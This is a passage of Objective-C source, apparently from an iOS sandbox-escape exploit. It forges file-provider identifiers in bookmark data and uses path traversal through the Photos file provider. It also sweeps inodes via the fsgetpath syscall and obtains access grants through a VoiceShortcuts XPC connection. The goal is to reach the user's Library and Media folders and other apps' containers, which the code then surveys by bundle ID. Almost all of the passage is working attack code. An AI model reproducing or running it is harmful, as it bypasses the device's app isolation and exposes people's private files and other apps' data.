              @"blobPrefix": have ? [gCarrierBlob substringToIndex:MIN(gCarrierBlob.length, (NSUInteger)16)] : @"",
              @"bytes": @(gCarrierBM.length) };
}

NSDictionary *ar_set_carrier_bookmark(NSData *bm) {
    if (!bm.length) return @{ @"ok": @NO, @"error": @"empty bookmark" };
    return AdoptBookmark(bm);
}

NSDictionary *ar_set_carrier_url(NSURL *url) {
    if (!url) return @{ @"ok": @NO, @"error": @"no url" };
    NSError *e = nil;
    NSData *bm = [url bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil
                                relativeToURL:nil error:&e];
    if (!bm.length)
        return @{ @"ok": @NO, @"error": [NSString stringWithFormat:@"bookmark failed: %@ %ld",
                                         e.domain, (long)e.code] };
    NSDictionary *r = AdoptBookmark(bm);
    if (![r[@"ok"] boolValue]) A(@"carrier incomplete: %@", r[@"error"]);
    return r;
}

#pragma mark - provider probe (forged identifier)

static NSDictionary *ProbeProviderDomain(NSString *prov, NSString *domOverride,
                                         NSString *item, NSTimeInterval timeout) {
    NSData *bm; NSString *blob, *dom;
    if (!Carrier(&bm, &blob, &dom))
        return @{ @"state": @"no-carrier",
                  @"error": @"no carrier bookmark — pick a file in iCloud Drive first" };
    if (domOverride != nil) dom = domOverride;
    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/%@/%@/%@", blob, prov, dom, item];
    NSString *er = nil;
    NSData *forged = RebuildWithKey(bm, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding],
                                    0x0101, NO, &er);
    if (!forged) return @{ @"state": @"error", @"error": er ?: @"rebuild failed" };

    NSDictionary *row = ResolveRow(forged, item, timeout);
    if (![row[@"state"] isEqualToString:@"wrapper"]) {
        NSString *err = row[@"error"] ?: @"";
        BOOL registered = [err containsString:@"-1005"];
        BOOL absent = [err containsString:@"-2001"] || [err containsString:@"-2014"];
        return @{ @"state": registered ? @"registered" : absent ? @"absent"
                        : ([row[@"state"] isEqualToString:@"timeout"] ? @"timeout" : @"refused"),
                  @"error": err, @"tokenClass": row[@"tokenClass"] ?: @"none",
                  @"tokenBytes": row[@"tokenBytes"] ?: @0, @"handle": row[@"handle"] ?: @(-1) };
    }
    return @{ @"state": @"granted",
              @"resolved": row[@"resolved"],
              @"url": row[@"url"],
              @"tokenClass": row[@"tokenClass"],
              @"tokenBytes": row[@"tokenBytes"],
              @"handle": row[@"handle"],
              @"consumeErrno": row[@"consumeErrno"],
              @"item": item,
              @"error": @"" };
}

#pragma mark - PhotosFileProvider route

static NSDictionary *PhotosTraversal(NSString *target) {
    NSString *item = nil;
    if ([target isEqualToString:kMediaRoot]) {
        item = @"../../../../../Media";
    } else if ([target hasPrefix:[kMediaRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../../Media" stringByAppendingString:[target substringFromIndex:kMediaRoot.length]];
    } else if ([target isEqualToString:kContainersRoot]) {
        item = @"../../../..";
    } else if ([target hasPrefix:[kContainersRoot stringByAppendingString:@"/"]]) {
        item = [@"../../../../" stringByAppendingString:[target substringFromIndex:kContainersRoot.length + 1]];
    } else {
        return @{ @"state": @"error",
                  @"error": @"photos route covers /private/var/mobile/Media and /private/var/mobile/Containers only" };
    }
    NSDictionary *r = ProbeProviderDomain(kPhotosProvider, @"", item, 8);
    return r;
}

NSDictionary *ar_photos_grant(NSString *path) {
    NSString *target = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSDictionary *before = Probe(target, NO);
    NSDictionary *row = [PhotosTraversal(target) mutableCopy];
    NSMutableDictionary *out = [row mutableCopy];
    out[@"path"] = target;
    out[@"route"] = @"photos";
    out[@"before"] = before;
    out[@"after"] = Probe(target, NO);
    out[@"ok"] = @([row[@"state"] isEqualToString:@"granted"]);
    return out;
}

#pragma mark - fsgetpath + inode map

#ifndef SYS_fsgetpath
#define SYS_fsgetpath 557
#endif

static long FsGetPath(char *buf, size_t len, fsid_t fsid, uint64_t objid) {
    return syscall(SYS_fsgetpath, buf, len, &fsid, objid);
}

static NSMutableDictionary<NSString *, NSNumber *> *gInoMap = nil;
static NSMutableDictionary<NSString *, NSNumber *> *gWalkCache = nil;
static NSDictionary *gSweepSummary = nil;
static NSLock *gInoLock = nil;

static NSLock *InoLock(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gInoLock = [NSLock new]; });
    return gInoLock;
}

/// Keep the map small: the Library is the point of the fid= route, and Containers /
/// Media only need shallow anchors for the walk-up. Everything else is counted, not kept.
static BOOL SweepKeep(NSString *p, NSUInteger *depthOut) {
    NSUInteger depth = p.pathComponents.count;
    if (depthOut) *depthOut = depth;
    if (IsUnder(p, kLibraryRoot)) return YES;
    if (IsUnder(p, kMediaRoot)) return depth <= 8;
    if (IsUnder(p, kAppRoot)) return depth <= 7;
    if (IsUnder(p, kGroupRoot)) return depth <= 7;
    return NO;
}

NSDictionary *ar_inode_sweep(unsigned long long maxInodes, double seconds) {
    struct statfs sfs;
    if (statfs("/private/var/mobile", &sfs) != 0)
        return @{ @"ok": @NO, @"error": [NSString stringWithFormat:@"statfs errno=%d", errno],
                  @"tried": @0, @"resolved": @0, @"stored": @0, @"elapsed": @0 };
    fsid_t fsid = sfs.f_fsid;

    NSString *ourContainer = [NSHomeDirectory() copy];
    NSMutableDictionary *keep = [NSMutableDictionary dictionary];
    NSMutableDictionary *cats = [NSMutableDictionary dictionary];
    NSDate *t0 = [NSDate date];
    unsigned long long tried = 0, resolved = 0, hidden = 0;
    char buf[PATH_MAX];

    void (^bump)(NSString *, BOOL) = ^(NSString *cat, BOOL isHidden) {
        NSMutableArray *c = cats[cat];
        if (!c) { c = [NSMutableArray arrayWithObjects:@0, @0, nil]; cats[cat] = c; }
        c[0] = @([c[0] unsignedLongLongValue] + 1);
        if (isHidden) c[1] = @([c[1] unsignedLongLongValue] + 1);
    };

    for (unsigned long long ino = 1; ino <= maxInodes; ino++) {
        if (-[t0 timeIntervalSinceNow] > seconds) break;
        tried++;
        if (FsGetPath(buf, sizeof(buf), fsid, ino) < 0) continue;
        resolved++;
        NSString *p = @(buf);
        if (!p.length) continue;
        struct stat st;
        BOOL accessible = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (!accessible) hidden++;

        NSString *cat;
        if (ourContainer.length && [p hasPrefix:ourContainer]) cat = @"our container";
        else if (IsUnder(p, kAppRoot)) cat = @"app data";
        else if (IsUnder(p, kGroupRoot)) cat = @"app groups";
        else if (IsUnder(p, kPluginRoot)) cat = @"extensions";
        else if (IsUnder(p, kLibraryRoot)) cat = @"user Library";
        else if (IsUnder(p, kMediaRoot)) cat = @"user Media";
        else cat = @"other";
        bump(cat, !accessible);

        if (SweepKeep(p, NULL)) {
            keep[p] = @(ino);
            if ([p hasPrefix:@"/private"]) keep[[p substringFromIndex:8]] = @(ino);
        }
    }

    NSMutableArray *catsOut = [NSMutableArray array];
    for (NSString *k in [cats.allKeys sortedArrayUsingComparator:^NSComparisonResult(NSString *a, NSString *b) {
        return [cats[b][0] compare:cats[a][0]];
    }]) {
        NSArray *c = cats[k];
        [catsOut addObject:@{ @"name": k, @"total": c[0], @"hidden": c[1] }];
    }

    double el = -[t0 timeIntervalSinceNow];
    NSDictionary *summary = @{ @"ok": @YES,
                               @"tried": @(tried), @"resolved": @(resolved), @"hidden": @(hidden),
                               @"stored": @(keep.count), @"elapsed": @(el),
                               @"categories": catsOut };
    NSLock *lock = InoLock();
    [lock lock];
    gInoMap = [keep mutableCopy];
    gSweepSummary = summary;
    [lock unlock];

    A(@"inode sweep: %llu tried, %llu resolved, %llu hidden, %lu stored, %.2fs",
      tried, resolved, hidden, (unsigned long)keep.count, el);
    return summary;
}

NSDictionary *ar_sweep_state(void) {
    NSLock *lock = InoLock();
    [lock lock];
    NSDictionary *s = gSweepSummary;
    NSUInteger n = gInoMap.count;
    [lock unlock];
    if (!s) return @{ @"ok": @NO, @"stored": @(n) };
    NSMutableDictionary *out = [s mutableCopy];
    out[@"stored"] = @(n);
    return out;
}

static NSNumber *InoFromMap(NSString *path) {
    NSLock *lock = InoLock();
    [lock lock];
    NSNumber *n = gWalkCache[path];
    if (!n) n = gInoMap[path];
    if (!n) {
        NSString *alt = [path hasPrefix:@"/private"] ? [path substringFromIndex:8]
                                                     : [@"/private" stringByAppendingString:path];
        n = gWalkCache[alt];
        if (!n) n = gInoMap[alt];
    }
    [lock unlock];
    return n;
}

/// The walk below resolves a path level by level; each level is a paid XPC round trip,
/// so the answers are memoised separately from the sweep map (which is published once
/// and must stay immutable for concurrent readers).
static void CacheIno(NSString *path, unsigned long long ino) {
    if (!path.length || !ino) return;
    NSLock *lock = InoLock();
    [lock lock];
    if (!gWalkCache) gWalkCache = [NSMutableDictionary dictionary];
    gWalkCache[path] = @(ino);
    if ([path hasPrefix:@"/private"]) gWalkCache[[path substringFromIndex:8]] = @(ino);
    [lock unlock];
}

static NSDictionary *FidGrant(unsigned long long ino) {
    return ProbeProviderDomain(kLocalProvider, @"",
                               [NSString stringWithFormat:@"fid=%llu", ino], 8);
}

/// Walk down from the deepest known ancestor, granting each level so the next readdir works.
static unsigned long long ResolveInodeByWalk(NSString *path) {
    NSArray<NSString *> *comps = path.pathComponents;
    NSString *anchor = nil;
    unsigned long long anchorIno = 0, anchorIdx = 0;

    for (NSInteger i = (NSInteger)comps.count - 1; i >= 1; i--) {
        NSString *a = [NSString pathWithComponents:[comps subarrayWithRange:NSMakeRange(0, (NSUInteger)i)]];
        NSNumber *n = InoFromMap(a);
        if (n) { anchor = a; anchorIno = n.unsignedLongLongValue; anchorIdx = (NSUInteger)i; break; }
    }
    if (!anchor) {
        for (NSString *boot in @[@"/private/var/mobile", @"/private/var"]) {
            if (![path hasPrefix:boot]) continue;
            for (unsigned long long i = 1; i <= 512; i++) {
                NSDictionary *r = FidGrant(i);
                if ([r[@"state"] isEqualToString:@"granted"] &&
                    [r[@"resolved"] isEqualToString:boot]) {
                    anchor = boot; anchorIno = i; anchorIdx = boot.pathComponents.count;
                    CacheIno(boot, i);
                    break;
                }
            }
            if (anchor) break;
        }
    }
    if (!anchor) return 0;

    unsigned long long curIno = anchorIno;
    NSString *curPath = anchor;
    for (NSUInteger i = anchorIdx; i < comps.count; i++) {
        NSString *want = comps[i];
        if (![FidGrant(curIno)[@"state"] isEqualToString:@"granted"]) return 0;
        DIR *d = opendir(curPath.fileSystemRepresentation);
        if (!d) return 0;
        unsigned long long next = 0;
        struct dirent *e;
        while ((e = readdir(d))) {
            if (!strcmp(e->d_name, want.fileSystemRepresentation)) { next = e->d_ino; break; }
        }
        closedir(d);
        if (!next) return 0;
        curIno = next;
        curPath = [curPath stringByAppendingPathComponent:want];
        CacheIno(curPath, curIno);
    }
    return curIno;
}

static NSNumber *InodeForPath(NSString *path) {
    NSNumber *n = InoFromMap(path);
    if (n) return n;
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) return @(st.st_ino);
    unsigned long long walked = ResolveInodeByWalk(path);
    return walked ? @(walked) : nil;
}

NSDictionary *ar_fid_grant(NSString *path) {
    NSString *target = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSDictionary *before = Probe(target, NO);
    NSNumber *ino = InodeForPath(target);
    if (!ino) {
        return @{ @"ok": @NO, @"state": @"no-inode", @"route": @"fid", @"path": target,
                  @"before": before, @"after": before,
                  @"error": @"inode unknown — run the inode sweep first" };
    }
    NSDictionary *r = FidGrant(ino.unsignedLongLongValue);
    NSMutableDictionary *out = [r mutableCopy];
    out[@"ok"] = @([r[@"state"] isEqualToString:@"granted"]);
    out[@"path"] = target;
    out[@"ino"] = ino;
    out[@"route"] = @"fid";
    out[@"before"] = before;
    out[@"after"] = Probe(target, NO);
    return out;
}

#pragma mark - generic route (caller bookmark)

static NSDictionary *GenericGrant(NSString *path) {
    NSDictionary *before = Probe(path, NO);
    if (![before[@"exists"] boolValue])
        return @{ @"state": @"untested",
                  @"error": [NSString stringWithFormat:@"lstat errno=%@ — this path cannot be bookmarked",
                             before[@"errnoValue"]] };
    NSError *e = nil;
    NSData *bm = [[NSURL fileURLWithPath:path] bookmarkDataWithOptions:0
                                       includingResourceValuesForKeys:nil
                                                        relativeToURL:nil error:&e];
    if (!bm.length)
        return @{ @"state": @"bookmark-failed",
                  @"error": [NSString stringWithFormat:@"%@ %ld", e.domain, (long)e.code] };
    NSDictionary *row = ResolveRow(bm, @"generic", 8);
    if (![row[@"state"] isEqualToString:@"wrapper"]) return row;
    return @{ @"state": @"granted", @"resolved": row[@"resolved"], @"url": row[@"url"],
              @"tokenClass": row[@"tokenClass"], @"tokenBytes": row[@"tokenBytes"],
              @"handle": row[@"handle"], @"error": @"" };
}

#pragma mark - routed unlock

NSDictionary *ar_unlock(NSString *path) {
    if (!path.length) return @{ @"ok": @NO, @"state": @"error", @"error": @"empty path" };
    if (!gProxy) {
        NSDictionary *c = ar_connect();
        if (![c[@"ok"] boolValue])
            return @{ @"ok": @NO, @"route": @"none", @"state": @"error",
                      @"error": c[@"error"] ?: @"could not connect to VoiceShortcuts" };
    }
    NSString *target = NormalizedPrivatePath([path stringByStandardizingPath]);
    NSDictionary *before = Probe(target, NO);

    NSString *route = @"none";
    NSDictionary *row = nil;
    if (IsUnder(target, kMediaRoot) || IsUnder(target, kContainersRoot)) {
        route = @"photos";
        row = PhotosTraversal(target);
    } else if (IsUnder(target, kLibraryRoot)) {
        route = @"fid";
        row = ar_fid_grant(target);
    } else {
        route = @"generic";
        row = GenericGrant(target);
        if (![row[@"state"] isEqualToString:@"granted"]) {
            NSDictionary *alt = ar_fid_grant(target);
            if ([alt[@"state"] isEqualToString:@"granted"]) { route = @"fid"; row = alt; }
        }
    }

    NSDictionary *after = Probe(target, NO);
    BOOL granted = [row[@"state"] isEqualToString:@"granted"];
    NSString *err = row[@"error"];
    if (!err.length && [row[@"state"] isEqualToString:@"no-carrier"])
        err = @"no carrier bookmark — tap “Carrier” and pick a file in iCloud Drive";

    return @{ @"ok": @(granted),
              @"state": granted ? @"granted" : (row[@"state"] ?: @"error"),
              @"path": target,
              @"route": route,
              @"resolved": row[@"resolved"] ?: (row[@"url"] ?: @""),
              @"ino": row[@"ino"] ?: @0,
              @"tokenClass": row[@"tokenClass"] ?: @"none",
              @"tokenBytes": row[@"tokenBytes"] ?: @0,
              @"handle": row[@"handle"] ?: @(-1),
              @"before": before,
              @"after": after,
              @"error": err ?: @"" };
}

#pragma mark - container survey

static NSString *MetadataBundleID(NSString *containerPath) {
    NSString *meta = [containerPath stringByAppendingPathComponent:
                      @".com.apple.mobile_container_manager.metadata.plist"];
    NSDictionary *m = [NSDictionary dictionaryWithContentsOfFile:meta];
    if (![m isKindOfClass:NSDictionary.class]) return @"";
    id bundle = m[@"MCMMetadataIdentifier"];
    if ([bundle isKindOfClass:NSString.class]) return bundle;
    id info = m[@"MCMMetadataInfo"];
    if ([info isKindOfClass:NSDictionary.class]) {
        id inner = info[@"MCMMetadataIdentifier"];
        if ([inner isKindOfClass:NSString.class]) return inner;
    }
    return @"";
}

NSDictionary *ar_scan_containers(NSString *root) {
    NSString *target = NormalizedPrivatePath([root stringByStandardizingPath]);
    NSDictionary *unlock = ar_unlock(target);

    DIR *d = opendir(target.fileSystemRepresentation);
    if (!d) {
        return @{ @"ok": @NO, @"root": target, @"errnoValue": @(errno),
                  @"unlock": unlock, @"containers": @[] };
    }
    NSMutableArray *out = [NSMutableArray array];
    struct dirent *e;
    int readError = 0;
    for (;;) {
        errno = 0;
        e = readdir(d);
        if (!e) { readError = errno; break; }
        if (!strcmp(e->d_name, ".") || !strcmp(e->d_name, "..")) continue;
        if (e->d_name[0] == '.') continue;

        NSString *p = [target stringByAppendingPathComponent:@(e->d_name)];
        struct stat st;
        BOOL haveStat = (lstat(p.fileSystemRepresentation, &st) == 0);
        if (haveStat && !S_ISDIR(st.st_mode)) continue;

        NSString *docs = [p stringByAppendingPathComponent:@"Documents"];
        int docCount = CountEntries(docs.fileSystemRepresentation);
        [out addObject:@{
            @"path": p,
            @"identifier": @(e->d_name),
            @"bundleID": MetadataBundleID(p),
            @"documents": @(docCount),
            @"size": @(haveStat ? (unsigned long long)st.st_size : 0),
            @"mtime": @(haveStat ? (double)st.st_mtimespec.tv_sec : 0),
            @"writable": @(access(p.fileSystemRepresentation, W_OK) == 0),
            @"readable": @(access(p.fileSystemRepresentation, R_OK) == 0),
            @"statted": @(haveStat),
        }];
    }
    closedir(d);

    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        NSString *ba = a[@"bundleID"], *bb = b[@"bundleID"];
        if (ba.length && !bb.length) return NSOrderedAscending;
        if (!ba.length && bb.length) return NSOrderedDescending;
        return [ba localizedStandardCompare:bb];
    }];

    return @{ @"ok": @(out.count > 0 || readError == 0), @"root": target,
              @"errnoValue": @(readError), @"count": @(out.count),
              @"unlock": unlock, @"containers": out };
}

#pragma mark - identity

NSDictionary *ar_identity(void) {
    struct utsname u;
    uname(&u);
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSString *build = @"";
    size_t len = 0;
    if (sysctlbyname("kern.osversion", NULL, &len, NULL, 0) == 0 && len) {
        char *b = malloc(len);
        if (b && sysctlbyname("kern.osversion", b, &len, NULL, 0) == 0) build = @(b);
        free(b);
    }
    return @{
        @"machine": @(u.machine),
        @"os": [NSString stringWithFormat:@"%ld.%ld.%ld", (long)v.majorVersion,
                (long)v.minorVersion, (long)v.patchVersion],
        @"build": build,
        @"bundleID": [NSBundle mainBundle].bundleIdentifier ?: @"",
        @"home": NSHomeDirectory() ?: @"",
        @"pid": @(getpid()),
        @"uid": @(getuid()),
        @"connected": @(gConnected),
    };
}
